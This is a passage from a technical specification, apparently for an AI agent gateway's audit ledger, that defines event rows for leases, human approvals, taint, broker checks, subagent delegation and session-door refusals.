credential proxy is asked to open it; `axis.pull_request`, how the call
ended. `pull_request` carries `tool_use_id`, `lease_id` (the lease holding
the github item), `route` (as on `axis.fetch`, §3.9.1), `repo`, `base`, `head`, `head_sha`, `head_sha_from` (`call`, or `last_push`: the session's last push to that branch that landed), `digest`, `title_chars`,
`body_chars`, `approval` (`approval_id`, `decision`, `approver`,
`approver_role`), `decision` (`approved` on the intent; `opened` \|
`refused` \| `failed`), and `reason` (a refusal: `no_grant`, `name_a_row`,
`unknown_row`, `ambiguous_row`, `row_not_held` (as on `axis.fetch`),
`not_write_capable`, `no_pull_request_scope`, `dest_not_named`,
`no_head_pattern`, `base_not_allowed`, `head_not_allowed`, `bad_head_sha`, `not_pushed`,
`bad_title`, `bad_body`, `no_approver`, `not_approved`, `lease_changed`,
`no_proxy`; a failure: the proxy's or the broker's reason, among them
`head_moved` (the branch was not at `head_sha`, so nothing was opened),
`head_moved_after_open` (GitHub opened it at another commit and the proxy
closed it) and `github_app_permission` (the installation lacks
`pull_requests: write`)), with `status` and `detail`
(GitHub's status and message, credential shapes masked) on `failed`, and
`number` and `url` on `opened`; `latency_ms`. Never the title or body.

### 3.10 `axis.catalog.admit`

Turn admission of catalog roles (`tool_plane/catalog_session.js`): which roles
the selector proposed for a user turn and what the broker minted for them.
Every row a turn needs gets one lease. The turn's own row is the turn lease;
every other row is a sibling of it, minted under the same parent at its own
row's envelope: no wider than the parent, and `WriteCapable` only beside a
`WriteCapable` turn lease, which an approver granted (`not_a_sibling`
otherwise). A session is never admitted at its start. `parent_lease_id` (the
lease the siblings hang off: the presented lease, else the work root),
`turn_lease_id`, `campaign_id`, `task_digest`, `task_source`, `jev_source`,
`replay`, `live`, `authorities`, one per role that is not waiting for
approval: `role_id`, `label`, `action`, `mint`, `lease_id` (the turn lease
for the turn's row, with `turn_row: true`; the sibling; or null), `envelope`,
`reason` (`plan_first` for a sibling wider than a plan-first turn's lease
may be, §3.5 for the taint cap), and `kept_from` (the turn whose sibling a
later turn took back, §3.16), and `held`, one per row waiting for approval: `role_id`, `label`,
`reason`. A held row has no lease. Never the task text.

### 3.11 `axis.lineage.authority_mismatch`

A `run` call claimed a catalog role its turn did not mint (or mint as
claimed); the call fell back to the turn lease. `seq`, `claimed_role_id`,
`derived_role_id`, `derived_lease_id`, `reason` (`not_minted`, …), and the
session lineage fields.

### 3.12 `axis.approval.pending`, `axis.approval.decided`, `axis.approval.carried`, `axis.approval.stop`

The approver (`approver/`). On Linux it takes the approver from the kernel on
its admin socket, and refuses an approve from the uid whose session asked
(`self_approval`); on Windows the approver is the name `gas-approve` sends.
The one approval by the session's own user is a plan, or a turn its catalog
row holds when that row says `approver: self`, on the requester socket, within
`APPROVER_SELF_APPROVE` (off when unset; `catalog` lets the row decide, up
to its own envelope), recorded with `approver_role` `requester`, whether it
was sent with `gas ask approve` or answered in the `gas claude` terminal:
both are the desk user on the requester socket, and nothing records which.
`approval` carries:

- **pending:** `approval_id`, `kind` (`command` for a held call; `web_fetch`
  for a held page; `search` for a held query, §3.9.4; `outside_call` for a
  held outside MCP call, below; absent for a held turn), `session`, `turn`, for a turn
  `envelope`, `category`, `labels`, `egress`, `held_lease_id`, for a call
  `seq`, `lease_id`, `rule_ids`, for a query `lease_id`, `provider`, `rule_ids`,
  `reason` (what held it: `confirm`, `row`, `tainted`), for a page `lease_id`, `url` (the redacted
  form §3.9.1 keeps; the approver is shown the URL that leaves, up to
  `url_chars`, with known credential shapes masked), `reason`, `requester`
  (whose session asks: `uid`, `user`, and `source`, `kernel` for the session
  door's user or `gateway_account` for the gateway's own account without a
  door), `taint` (the session's taint summary, §3.5), for a turn or plan
  `authority_id` (the selected decisions, every selected row's effective
  grant and the outside tools offered, §17; unrelated edits do not count),
  `grant_id` (the digest of the primary and the rows approval releases),
  and `requested_at`. A plan also
  carries `classified` (what the user's request was classified as),
  `held` (whether the turn was held for a person) and `egress`. A turn and a
  plan carry `approver_rule` (`self` \| `approvers`, the narrowest `approver`
  of the turn's category and of the rows that held it, a row the catalog lacks
  counting as `approvers`; null when none says) and `held_by` (what held the
  turn: `row` for a `require_approval` row, `confirm` for DefenseClaw,
  `envelope` for `WriteCapable`, `other`), and a turn, a plan and a pull
  request carry `row_envelope` (the widest envelope of the rows that name the
  request; null when one is unknown), from which the approver decides
  whether its requester may approve it (`APPROVER_SELF_APPROVE`). The
  approver's own log records that as `self_approvable`: `true`, or the reason
  not (`self_approve_off`, `row_approvers`, `not_self_row`, `beyond_limit`,
  `beyond_row`, `beyond_request`, `held`, `floor_hold`, `floor_publish`,
  `tainted`, `not_a_plan`). The user's own words for a held turn, which the
  developer is shown, go to the approver and never to this ledger; the
  approver's log keeps their digest (`asked_digest`).
  A held turn or a plan of a tainted session whose work's files changed under
  a taint not cleared (the session's own after `wrote`, or an earlier
  session's carried by files, §3.5) carries `changes`, what its approver was
  shown of them (`gateway/work_changes.js`): `base_lease_id` (the `wrote_base`
  of the taint with the earliest `wrote_at`; the work-root when any such
  taint has no `wrote_base`, or, with more than one, no `wrote_at`),
  `head_lease_id` (what a pull would bring, the sandbox's files synced back
  first, whatever `GAS_PROJECT_SYNC_MS`); or, once the work has a staged head
  (`GAS_TURN_STAGING`), which is what a pull sends, `head_generation` and
  either `base_generation` (the `wrote_generation` of the taint with the
  earliest `wrote_at`, when every such taint has one and the head still keeps
  that generation's manifest, its latest 256) instead of both lease ids, or
  `base_lease_id` as above with `head_lease_id` the work-root, compared with
  the head's tree,
  `digest` (every changed name with its size, sha256 and execute bit on each
  side), `counts` (`added`, `modified`, `deleted`), `clipped` (the diff the
  approver read stopped short), and `advice`: DefenseClaw's on what the
  changes add, `class`, `severity`, `rule_ids`, `reachable`, `policy_digest`,
  `flagged` (how many files it found something in), `read`, `unread` (binary or
  too large), `truncated`, or `null` with no consult; or `error` and `advice`
  when they could not be compared, and then the request clears nothing. Never
  names or content: the two lease directories hold them. The approver is
  shown the list and a diff, each changed file's whole diff page by page with
  DefenseClaw's verdict on that file (`gas-approve files`), and clears only
  with `digest`, which `gas-approve show` gives (on a plan, after the plan's
  own digest). The pages and the per-file verdicts are not on this row.
  With `kind` `release` (`GAS_TURN_STAGING=on`, §3.9.6): a staging's release
  held for an approver, with `release` (`staging_id`, `by` `agent` \|
  `developer`, `from_session` and `from_turn` (the staging's), `base_generation`,
  `generation` (the head's when asked), `marked`, `rows`: the catalog rows
  whose leases committed into the staging), `approver_rule` (the narrowest of
  those rows' `approver`, `approvers` for a row the catalog lacks, null when
  none says), `requester`, `taint` (the session's, or, when it is not tainted,
  the staging's mark), and `changes` as above, without `base_lease_id` and
  `head_lease_id`: the staging's changes to the head it started from. It is
  approved only with their `digest` (`gas-approve show`, or `gas-ask show` for
  its requester, unless `approver_rule` is `approvers` under
  `GAS_PROFILE=production`), and it clears no taint.
  With `kind` `outside_call` (`GAS_ROW_DESTINATIONS=on`, §3.7): an outside
  MCP call held for an approver, with `call` (`offered`, `reason`
  `not_in_row` \| `destination_held`, `row`, the one it asks for or the
  one whose destination it held, `lease_id`, `tool_id` (the tool as the turn
  lease's stamp names it), `args_digest`, `destination_count`, and `held`: `arg`, `reason`
  as on `axis.outside_call`, `value_digest`), `requester` and `taint`. The
  approver is shown all arguments and all held values by `gas-approve show`;
  this row keeps only digests. `call_digest` binds the whole request and is
  required to approve. Its `decided` row adds `offered`, `reason`, `row`
  and `call_digest`. It does not mint a turn or clear taint. An approved
  `not_in_row` call is recorded with the broker first (below), as `kind`
  `outside_tool`.
- **decided:** `approval_id`, `kind`, `turn` or `seq`, `decision`
  (`approved` \| `denied` \| `expired`, or `unavailable` when the approver
  could not be reached or refused the request, `reason` saying why),
  `outcome` (`stale`, `epoch_changed` when the turn's `authority_id` is no
  longer the one it was asked under, `taint_changed` when the session's taint
  is no longer the `taint` the approver was shown (the turn is then asked
  again, with the current taint), `changes_changed` when an approve that
  clears answered `changes` the work's files no longer match (a turn is asked
  again, with the changes as they are; a plan's agent is told to submit it
  again), `changes_unread` when an approve that clears answered `changes`
  with `error` (asked again in the same way), `mint_failed`, `ran`, or a
  `block_reason`),
  `approver`, `approver_uid` and
  `approver_source` (`kernel` \| `claimed`; null when expired), for a turn, a
  call, a plan or a question `approver_role` (`requester` for the developer
  whose session asked, on the approver's requester socket; `approver`
  otherwise; null when expired), `reason`,
  `latency_ms`, and the `lease_id` an approved turn was minted, or `run_seq`,
  the approved call's `command.seq`. A turn or plan whose pending row had `changes`
  adds `changes_digest` and `advice_class`, the changes and DefenseClaw's
  advice the decision answered, and `cleared_taint`, whether it cleared: who
  decided what, on which changes, with which advice, in one row. A `release`
  adds `staging_id`, `changes_digest`, `advice_class`, and `outcome` and
  `generation` from applying it (`released`, `approval_stale`, `conflict`,
  `denied`, `expired`, `unavailable`, `superseded` when a later release of
  the same staging asked again first, `no_staging`, `missing_content`,
  `release_failed`).
- **carried:** a new turn kept the current turn's lease and approval instead
  of ending them: it asked for the same set of grants including siblings,
  the session is not tainted, its classifier did not fail, the leases
  are live and still fit, the approval's `authority_id` is still the one in
  force, and the approval is pending or was approved within
  `GAS_APPROVAL_CARRY_S`. An approved one carries only to a turn of its own
  category: a turn with none or another gets a lease of its own and no row.
  If that turn is ReadOnly the approved lease is set aside, ACTIVE but out of
  reach of its calls, and a later turn of the approved category within the
  window carries it again: `from_turn` is then the approved turn, not the one
  before. `approval_id`, `state` (`pending` \| `approved`),
  `from_turn` (the turn that asked), `turn`, `envelope`, `category`,
  `lease_id`. With `kind` `packages`: a registry rebuild (§3.10) took the
  work's earlier approval of the same request instead of asking:
  `approval_id` (the approval taken), `from_session` (the session it was
  given in), `turn`, `registry`, `stage`, `packages` (as the approver was
  shown them), `lease_id` (the turn lease rebuilt into). The packages are
  compared by `class`, `why`, `required_by` and name: at the `names` and
  `consult` stages the project alone, since a rebuild pins the version the
  approved request installed; at the others with its version.
- **stop:** `approver`, `approver_uid`, `approver_source`, `reason`,
  `revoked` (the lease ids retired), `sandbox_killed`.

A refused approve leaves the request waiting and is in the approver's own log
(`refused`, with the approver's uid and the reason), not in these rows. So is
a turn approve the broker did not record (`unrecorded`, below). A held
command longer than the approver lists whole (4,096 characters) is refused
before it waits: the approver's log has `refused` with `command_too_long`, and
the decided row has `unavailable` and the command stays blocked.

With a broker approver socket, a turn approval, or a plan's (`envelope` is
what the plan needs, `labels` empty), is recorded by the broker before the
gateway hears of it, in the broker's own rows (§3.14):

- **`axis.approval.recorded`:** `approval_id`, `lease_id` (the held lease),
  `turn`, `envelope`, `category`, `labels`, `grant_id` (rechecked against
  the broker's catalog at record and at each spend), `approver`, `approver_uid`,
  `approver_source`, `approver_role` (`requester` \| `approver`; an approver
  that sends none is `approver`), `expires_at`; `identity.session`. The
  broker checks a `requester` record against the catalog it holds, whatever
  the approver decided, and refuses one for a publish row unless the row
  says `self` and all its work leaving the host is a push to a repository
  it names (`requester_publish`), for a row that says `approvers`, a held turn whose
  row says nothing, or a plan a `require_approval` row covers without
  `approver: self` (`requester_not_allowed`), or with no catalog
  (`requester_no_catalog`); the approval is then not recorded. An outside
  tool's approval (`kind` `outside_tool`, §3.7) adds `tool`, `row_digest`,
  `parent_lease_id` (the session's work root) and `taint_ref` (the taint the
  approver was shown, null for none); it is refused when the row is not the one
  the approver was shown (`approval_grant_changed`), and is an approver's only
  (`requester_not_allowed`), for a tool the held turn lease was offered
  (`tool_not_offered`), under a row that grants it (`row_does_not_grant_tool`)
  and is not `require_approval` (`row_needs_turn_approval`), and is never a
  turn's or a child's approval. A pull
  request's approval (§3.9.5) adds `pull_request` (`repo`, `base`, `head`,
  `digest`); one without them is `invalid_pull_request`, and a `requester`
  one stands only on a row that says `self` and names its repository
  (`requester_publish`). It never mints a turn (`approval_other_kind`).
- **`axis.approval.used`:** `approval_id`, `lease_id` (the lease it minted,
  or for a pull request or an outside tool the lease it was asked under), `use`
  (`turn` \| `catalog_child` \| `pull_request` \| `outside_tool`), and the `label` of a catalog child.

A turn lease asked for with an approval the broker does not hold, or holds
for another session, category, parent, or a narrower envelope, or that has
expired or was used, is minted held; the gateway's `decided` row then says
`mint_failed`.

The approver sees the redacted command or query; these rows never carry it.
Approving a query approves that query only, and clears no taint. A held
page's row carries the redacted URL, not the URL the approver is shown.

### 3.13 `axis.sandbox_sync_failed`

A lease's directory did not sync back from the session sandbox, so the
sandbox was kept with the lease's work in it. `lease_id`, `sandbox`
(`id`, `backend`, `assurance`), `reason`, `sync_error`, lineage fields.

### 3.14 Broker rows

Written by the broker process itself, in the transaction they record:

- **`axis.ticket.checked`:** a service asked the broker whether a ticket is
  good. `kind`, `purpose`, `command_id` or `grant_id`, `ok`, `reason`,
  `authority` (the authority log position it was answered at, §17) and, on a
  yes to a `ticket` or `file` question, `leases` (the leases it was given on).
  Purpose `pull_request` carries `approval_id` (`broker/checks.js`
  checkPullRequest; a yes spends it). Kind
  `person` is the credential proxy asking before it hands a session a
  person's token for one request (`broker/checks.js` checkPersonLease):
  `lease_id` (the session's work-root), `server`, and `uid`, its owner as the
  kernel named them, when it is live.
  Every row carries `check_id` (`chk_` and 24 hex digits) and `stage`: `issue` when a
  ticket is issued, `effect` when the service asks right before the effect,
  `hold` when the mail applier asks before it reserves a hold. A yes names
  its `stage` too, and the mail applier reserves a hold only on one that says
  `hold`: a broker that judged the question as a send did not ask whether
  the grant is spent or expired (`broker_too_old`).
  The service writes the `check_id` into its own record of the effect: the
  SQL and mail appliers into their journals, and the credential proxy into
  its log, on a line right before each send to the git host and each pull
  request it opens (`... check_id=<id> <purpose> <command or approval>
  ... sending`) and one after it with the answer's status. The file hop
  (kind `file`) and the hand-out of a person's token (kind `person`) do not
  record it.
  A ticket routes a request but does not authorise it alone: the
  credential proxy asks again (kind `ticket`, stage `effect`) before each
  send to the git host, the remint retry included; the SQL applier asks
  (kind `sql`, `grant_id`) right before the statement runs, once the
  database is free, and again when another connection took it in between
  (one apply can then have several rows), but not when the database already
  holds the receipt of this very apply, which it reports as applied; the mail
  applier asks (kind `mail`, `grant_id`) twice: before it reserves a hold
  (stage `hold`), and again right before it hands a confirmed hold to SMTP
  (stage `effect`), since a lease can stop between the two. Kinds `file` and
  `sql` are always stage `effect`.
  `lease_id`, and `writer_lease_id` for an export, name the leases checked
  when the answer reached them; a refusal names the lease that stopped it
  (`lease_not_active`, `parent_not_active`, `writer_lease_not_active`,
  `writer_parent_not_active`, or `lease_expired`, `parent_expired` and their
  `writer_` forms for one past its `expiry`, which the broker compares with
  the clock at each check and then marks `EXPIRED`). Kind `sql` also refuses `not_a_sql_grant`,
  `grant_mismatch` (slot, resource, precondition or the digest of slot,
  resource and body), `grant_spent` and `grant_expired`; kind `mail` refuses
  `not_a_mail_grant`, `grant_mismatch` (slot, the digest of slot, subject and
  body, or a `valid_until` that is not the whole seconds of the grant's own),
  `valid_until_missing` and `unknown_stage` (neither `hold` nor `send`). At
  stage `hold` it also refuses `grant_spent` and `grant_expired`; at the send
  the grant was spent when the hold was made, and confirm judged the
  deadline. Both refuse `dest_mismatch` when
  what the slot stands for differs from what the publish lease holds, and
  `dest_missing` when the applier did not say: it sends a digest of the
  database, statement and parameters it is about to run, or of the hold's own
  sender and recipient, because it reads a catalog of its own. This finds a
  stale or edited catalog, not an applier that reports one destination and
  uses another. The row is written before the answer is
  sent; when it cannot be, the answer is `decision_not_recorded` and the
  service does nothing. A service that gets no answer does nothing either
  (`broker_unavailable`, `broker_timeout`, or, with `GAS_BROKER_UID` set,
  `broker_no_socket`, `broker_socket_owner` and the like when the socket is
  missing or not the broker's). Before a
  hold, any refusal or no answer reserves nothing: the applier answers the
  caller with the reason (and the `check_id` when the broker recorded one)
  and journals `hold_refused`; a hold it does reserve journals the yes's
  `check_id` on its `held` entry. A request that repeats one for a mail the
  grant already holds (an answer lost to a restart) reserves nothing and is
  not asked about: it gets that hold back as it is now, `conflict` when it
  is another message. At the send, the mail applier leaves
  the hold confirmed for a later drain. A recorded refusal that will not
  change (a lease stopped or expired, or one whose work it received,
  `dependency_not_active`; `not_a_mail_grant`, `grant_mismatch`,
  `dest_mismatch`: a hold keeps the recipient it was made with)
  moves it to canceled with a `refused` journal entry naming the `check_id`;
  after any other, such as `unknown_grant`, it waits as well.
  For kind `mail` at the send alone (not at the hold), a lease that ended
  only because its turn was over still counts, and the row names it in `turn_over`: its revoke is
  `turn-over:<lease_id>` and no other revoke of it succeeded, before or
  since, it is inside its `expiry`, its parent and every lease above are
  ACTIVE, the catalog in force still grants what it held, and the work it
  received from other leases still stands (else `dependency_not_active`, as
  for a lease still ACTIVE). A turn's lease
  replaced or narrowed while the turn goes on (for taint, or an authority
  change), and one under a turn's lease, do not.
  A yes says the effect was allowed, not that it ran. The row is written
  before the answer, so it is there too when the answer came too late (a
  broker that stalls past the service's timeout still answers once it
  resumes), or when the service stopped before it acted. Whether it ran is in
  the service's own record: for a mail, the hold's `receipted` journal entry
  (`quarantined` with reason `smtp_indeterminate`: it may have been sent);
  for an SQL apply, the journal's `receipt` with status `applied`, or the
  grant's row in the database's `gas_grant_receipt`; for a push, fetch or
  pull request, the proxy's log line with the git host's status. The SQL and
  mail appliers journal the `check_id` before they act, so a yes of kind
  `sql` or `mail` whose `check_id` is not in their journal led to nothing.
  A confirmed hold that does not read is not sent unasked: it waits for a
  later drain (`not_sent`, `hold_unreadable`), or is quarantined when its
  bytes are not a hold.
- **`axis.receipt.redeemed`:** the session sandbox redeemed a call's
  pre-exec receipt. `identity.session`, `command_id`, `handle_id`, `lease_id`,
  `lease_epoch`, `policy_digest` (the policy the call runs under),
  `authority` (the authority log position it was redeemed at, §17). The
  policy must be one the lease is entitled to now: the ReadOnly floor, or its
  envelope's or envelope and capabilities' verified policy as the files are
  now, not the digest it was minted with (`policy_not_entitled`).
  A receipt bound to one command (a native Bash call, §6.11) adds
  `argv_sha256`: it redeemed only because the helper's digest of the argv it
  was about to run (`exec_digest`, `sandbox-helper/src/broker.rs`) was that
  one; any other is refused with `command_mismatch`.
- **`axis.authority.changed`:** the ledger's writer revoked a lease because
  it no longer fits what is in force (§17, lease stamp). `lease_id`,
  `campaign_id`, `lease_epoch` (unchanged: a revoke does not bump it),
  `reason` (`lease_model_changed` \| `row_removed` \| `approval_required`
  \| `envelope_narrowed` \| `egress_narrowed` \| `axis_narrowed` \|
  `tools_added`; `lease_model_changed` is a lease minted under the lease
  model before siblings, stamp version 2, with `changed`
  `{field: "stamp", granted: 2, current: 3}`), `kind` and `label` (the stamp's), `granted` (the row
  version the lease was minted under) and `current` (that row's version in
  force now, null once removed), `catalog` (the digest of the catalog file in
  force), `changed` (`{field, granted, current}`: the field that no longer
  fits, as the lease holds it and as the row grants it now; null for
  `tools_added`), `added` (up to 16 tool ids, for `tools_added`), `seq`
  (when a call found it), `revoked`. Its calls are refused
  `block_reason=authority_changed`; leases that still fit carry on.
- **`axis.authority.carried`:** a re-admitted turn's catalog child that
  still fits was minted under the new turn lease with the same envelope,
  egress, capabilities and stamp, and the old one revoked. `lease_id` and
  `lease_epoch` (the new lease's: the old one's + 1), `from_lease_id` and
  `from_lease_epoch`, `parent_lease_id` (the new turn lease),
  `from_parent_lease_id`, `label`, `granted` (the row version it holds),
  `envelope`. The new lease starts from the old one's files
  (`axis.workspace_seed` with `carried: true`).
- **`axis.row.withdrawn`:** an approver withdrew a catalog row for every
  session at once (`gas-approve withdraw-row`, `broker/row_withdrawal.js`).
  Written by the broker with the authority-log record that does it (an
  `admission` record of kind `row.withdraw` on `lease_id` `row:<label>`).
  `label`, `withdrawal_id`, `reason`, `approver`, `approver_uid`,
  `approver_source` (`kernel` in production), `row_digest` (the row's
  version in force), `signed_row_digest` (its version in the signed catalog,
  which differs when the catalog file was narrowed since),
  `authority_version` and `manifest_digest` (the signed
  manifest it was recorded under, null without one), `catalog_digest`,
  `requested_at`. From then on every lease stamped with the row and minted
  before it, and every lease under one, is refused at its next admit,
  redeem, publish grant, push or fetch ticket, file grant and staging
  release with `row_withdrawn`, and no lease is minted under the row and no
  approval of it is recorded, for a turn or an outside tool; an outside tool
  added under the row before the withdrawal is not granted, also after a
  restore. No lease row changes and no session is
  enumerated: each check reads the log in its own write.
- **`axis.row.restored`:** the withdrawal `withdrawal_id` of `label` was
  lifted: `by` `approver` (`gas-approve restore-row`: `approver`,
  `approver_uid`, `approver_source`, `reason`) or `catalog` (a newer signed
  catalog, at the broker's start, whose manifest version is higher than the
  one the withdrawal was recorded under and whose row is neither the
  withdrawal's `row_digest` nor its `signed_row_digest`: `authority_version`, `manifest_digest`, `row_digest` null when
  removed, `reason`). Leases may be minted under the row again; the leases
  the withdrawal refused stay refused.
- **`axis.row.withdrawal_kept`:** at the broker's start, a newer catalog
  carries a withdrawn row unchanged (as signed or as in force at the
  withdrawal), so the withdrawal stays: `label`,
  `withdrawal_id`, `authority_version`, `withdrawn_under`, `row_digest`.
- **`axis.row.refused`:** a check refused a lease because of a withdrawal.
  `check` (`admit`, `mint`, `staging`, `receipt.redeem`, `harness.redeem`,
  `service.redeem`), `reason` (`row_withdrawn`), `label`, `withdrawal_id`,
  `withdrawn_lease_id` (the lease stamped with the row: the one refused or
  one above it), `withdrawn_at`, and what was asked: `lease_id` (null on a
  `mint`, with `parent_lease_id` and `kind`), and `seq`, `campaign_id`,
  `not_live` (`turn` or `source` on a release), `staging_id` or
  `command_id` where there is one. Refused publish grants
  and fetch or push tickets keep their own rows (`axis.publish_grant`,
  `axis.ticket.checked`), with `admission.withdrawal` or `withdrawal`
  naming the same.
- **`axis.policy.changed`:** the ledger's writer found a policy file at a
  version other than the last one it recorded (§17, policy versions).
  `changed` (`{file, from, to}` for each file that moved: `from` null the
  first time the ledger records it), `versions` (every file's version now).
  Files: `policy:<Envelope>` (each envelope's AXIS policy: `policy:ReadOnly`
  and `policy:ExecuteLocal`; WriteCapable runs under ExecuteLocal's, and a
  ledger from before that also has `policy:WriteCapable`), `axis_capabilities`,
  `lease_limits`, `admission_rules`. A version is the file's `sha256:`, or
  `unreadable[:code]`. Recorded when the writer first sees the change and at
  its start against the last event; no lease is revoked and `lease_epoch`
  does not move.
- **`axis.harness.intent`:** the broker issued a receipt to start the
  session's harness in its sandbox, under the lease the session is bound to.
  `identity`, `command_id`, `handle_id`, `lease_id`, `campaign_id`,
  `lease_epoch`, `harness_sha256` (the digest of exactly what will start),
  `authority` (§17), as on the next three and `axis.terminal.attach`.
- **`axis.harness.redeemed`:** the helper redeemed that receipt, once, right
  before starting the harness. `identity.session`, `command_id`, `handle_id`,
  `lease_id`, `lease_epoch`, `harness_sha256`.
- **`axis.service.intent`:** the broker issued a receipt to start one service
  in the session's sandbox, from the lease the session is bound to, which
  holds the catalog's `services` egress. `identity`, `command_id`,
  `handle_id`, `lease_id`, `campaign_id`, `lease_epoch`, `service_sha256`
  (the digest of the service's id, argv and env).
- **`axis.service.redeemed`:** the helper redeemed that receipt, once, right
  before starting the service, with the lease still live and still holding
  `services`. `identity.session`, `command_id`, `handle_id`, `lease_id`,
  `lease_epoch`, `policy_digest` (the policy the service runs under, one the
  lease is entitled to), `service_sha256`.
- **`axis.publish_grant`:** a publish grant was refused at mint (liveness).
  `command_id`, `lease_id`, `writer_lease_id`, `publish_lease_id`,
  `walked_depth`, `reached_root`, `admission` (`decision: refuse`, `reason`).
  With `reason` `dependency_not_active` (the publisher or the export's writer
  holds work of a lease that was stopped, §12), `dependency` names that lease.
- **`axis.terminal.attach`:** the broker let a person's terminal onto the
  session's harness, at the session door (`gateway/door_terminal.js`): the
  work's root lease and every ancestor are ACTIVE, and the person is the uid
  the session door read from the kernel when the session started (the lease's
  `principal_uid`, with `principal_source=kernel`). `identity.session`,
  `lease_id` (the work's root), `lease_epoch`, `uid`, `sandbox_id`, `size`
  (`rows`, `cols`). A refused attach is the door's `axis.session_door` row
  and no other: the gateway attaches on the sandbox helper first, so a
  terminal the helper refused (`terminal_in_use`) never reaches the broker,
  and one the broker refused is let go before anything is relayed.
- **`axis.terminal.detach`:** that terminal's end. `identity.session`,
  `lease_id`, `uid`, `sandbox_id`, `bytes_out` (the harness's screen, after
  the sandbox helper's filter), `bytes_in` (the person's keys), `dropped`
  (what the filter dropped, by kind), `reason`: `client_left`,
  `harness_ended`, `lease_not_active` (the broker no longer confirmed the
  lease, at the epoch attached; asked every 5 s), `helper_closed` or
  `gateway_closing`. Never the terminal's content.
- **`broker.authority_manifest`:** at start, the authority manifest the broker
  accepted (`GAS_AUTHORITY_MANIFEST`, `shared/authority_manifest.js`), before
  it opens a socket. `version`, `manifest_digest`, `key_id`, `created_at`,
  `created_by`, `floor` (the lowest version it would accept), `files` (each
  trusted file's name and SHA-256). Every lease it then mints carries
  `version`; a later start refuses a lower one.

### 3.8 `axis.subagent.{start,end,refused}` (unified gateway, `GAS_DELEGATE=on`)

One `start` and one `end` row per `delegate` call that minted a subagent's
lease (`gateway/subagent.js`), on the delegating session at its turn's lease;
one `refused` row per call that did not. `subagent` carries:

- **start:** the subagent's `session` and `lease_id`, its `parent_lease_id`
  (the turn), `depth` (its level: 1 under a top-level turn), `root_session`
  (the top-level session of its tree), `proposed` (the `envelope`, `category`
  and `approval` its task was classified as), the granted `envelope`, `held`
  (WriteCapable without an approver), `capped` (narrowed to the turn's
  envelope), `egress`, `axis`, `task_digest`, `task_chars`, the call's
  `tool_use_id`, `inherited_taint` (the delegating session's `taint_id`, or
  `null`), the `harness`'s name, `timeout_ms` and `deadline_ms` (epoch ms).
- **end:** `session`, `lease_id`, `depth`, `outcome` (`answered` \| `failed` \|
  `timed_out` \| `revoked` (also one that answered, but whose lease or any
  lease above it was revoked or past its expiry by the time its changes would
  be delivered, or whose work no longer stands, so the turn's dependency on
  it (§12) was refused: they are not; `failed` when the ledger could not
  record it) \| `cancelled` \|
  `stopped` (the delegating session ended) \| `harness_failed`), `exit_code`, `signal`, `duration_ms`,
  `tool_calls` (the subagent's `run` calls), `answer_digest`, `answer_chars`,
  `truncated`, `tainted` (the reasons its own reads tainted it, which taint the
  delegating session too), `revoked` (how many of its leases were revoked when
  it ended), `changes` (`null`, or the counts `added`, `modified`, `deleted`,
  `delivered` (the turn's `inbox/subagent-<id>`), `files_included`, `bytes`
  and `changed_here_too`: the changed paths the turn changed too meanwhile),
  `error`.
- **refused:** `reason` (`empty_task`, `no_turn`, `session_ending`,
  `no_time_left`, `parent_not_synced`, `consult_veto`, `subagent_depth`,
  `subagent_fanout`, `subagent_limit`, or the mint's code), `task_digest`,
  `tool_use_id`, and for the limits `depth` and `limits` (`depth`,
  `children`, `live`).

The subagent's own rows (`axis.session_start`, its turns' `llm.request` and
`axis.toolcall`) are under its own `session` and its own leases, which hang
off the delegating turn's (CAMPAIGN_JOIN.md). A subagent's lease has
`subagent_depth` in `leases`; no other lease does. A subagent's own
subagents' rows are its gateway's: `session` is the subagent's, and
`root_session` the top-level one. A subagent whose delegating session was
tainted, or whose work is (§3.5), starts tainted: its first `axis.taint` row
has `reasons` `["inherited"]`, `inherited_from`, the delegating session when
that session was tainted, and `inherited`, the sessions that keep the work
tainted. Never the task or the answer.

### 3.15 `axis.session_door` (unified gateway, `GATEWAY_SESSION_DOOR`)

One row per start the session door refused (`gateway/session_door.js`).
`refused` carries `reason`, `peer_uid` and `peer_pid` (the caller as the
kernel named it, `null` when it could not be read) and `peer_user` (that
uid's account, or `null`). Reasons: `session_belongs_to_another_user` (the
session was started by another uid), `user_mismatch` (the caller's account
is not in `GATEWAY_DESK_USERS_FILE`, or, without that file, is not the one
`AXIS_USER` names), `desk_users_missing` (`GATEWAY_DESK_USERS_FILE` is set
and the file is missing or names nobody), `desk_users_unreadable` (it cannot
be read, or a line in it is not one account name), `peer_is_root`,
`peer_is_the_gateway` (the gateway's own account, in the system layout),
`peer_has_no_account`, `peer_unreadable`. The
identity block is the session's own: before the session starts it is still
the asserted one. Lineage fields only once the session has a lease. A start
the door accepts is the `axis.session_start` that follows, with
`identity.user_source=kernel`, `identity.uid` and `session_door.pid`.

One row, too, per terminal the door refused (`POST /session/terminal`,
`gateway/door_terminal.js`), with `refused.route` `terminal`. Its reasons are
those above, and: `session_not_started`, `no_terminal` (the harness runs
without one), `session_has_no_work`, the broker's refusals of the attach
(`not_the_owner`, `owner_not_kernel_named`, `unknown_lease`,
`lease_not_active`, `parent_not_active`, `dependency_not_active`,
`lineage_too_deep`, `invalid_attach`, `store_unavailable`), `terminal_in_use` (another client is attached to it) and
`terminal_unavailable` (the sandbox helper refused it otherwise). A terminal
the door opened is the broker's `axis.terminal.attach` (§3.14).
### 3.16 `axis.turn_end` (unified gateway)

Emitted when the next turn revokes the previous turn's lease and everything
under it, any subagent's lease minted under it and that subagent's own turns,
with the turn's siblings (§3.10) the next turn does not keep. With
`GAS_TURN_LEASE=authority`, a sibling the next turn does not ask for stays
ACTIVE, out of reach of every call, for up to `GAS_LEASE_ASIDE_S` (900 s by
default), for a later turn whose decision for the row has the same grant (the
row's envelope, egress and AXIS capabilities after the taint cap, and the same
taint), which takes it back (`kept_from`, §3.10); `aside` names those, and is
absent when none was set aside. A sibling minted on an approval is never set
aside; `GAS_LEASE_ASIDE_S=0` ends every sibling with its turn. With
`GAS_TURN_STAGING=on`, the turn's own lease waits the same way: `aside` names
it, `revoked` only what was under it, and a later turn that asks for exactly
its authority takes it back (`axis.turn_lease_kept`, below). It ends with its
turn when it was held, approved, re-minted within its turn or minted for a
plan, froze an export, or was minted before the session's taint. One lease
waits per catalog row; a newer one ends it. It is the turn's end, so it carries the ended
turn's `trace_id` (its `parent_span_id` is that turn's root span) and the §10
lineage fields of the ended turn's lease. `turn_end` carries `turn` (the
ended turn), `lease_id` (its lease), `reason` (`next_turn`, or `carry_expired` below), `next_turn`, and
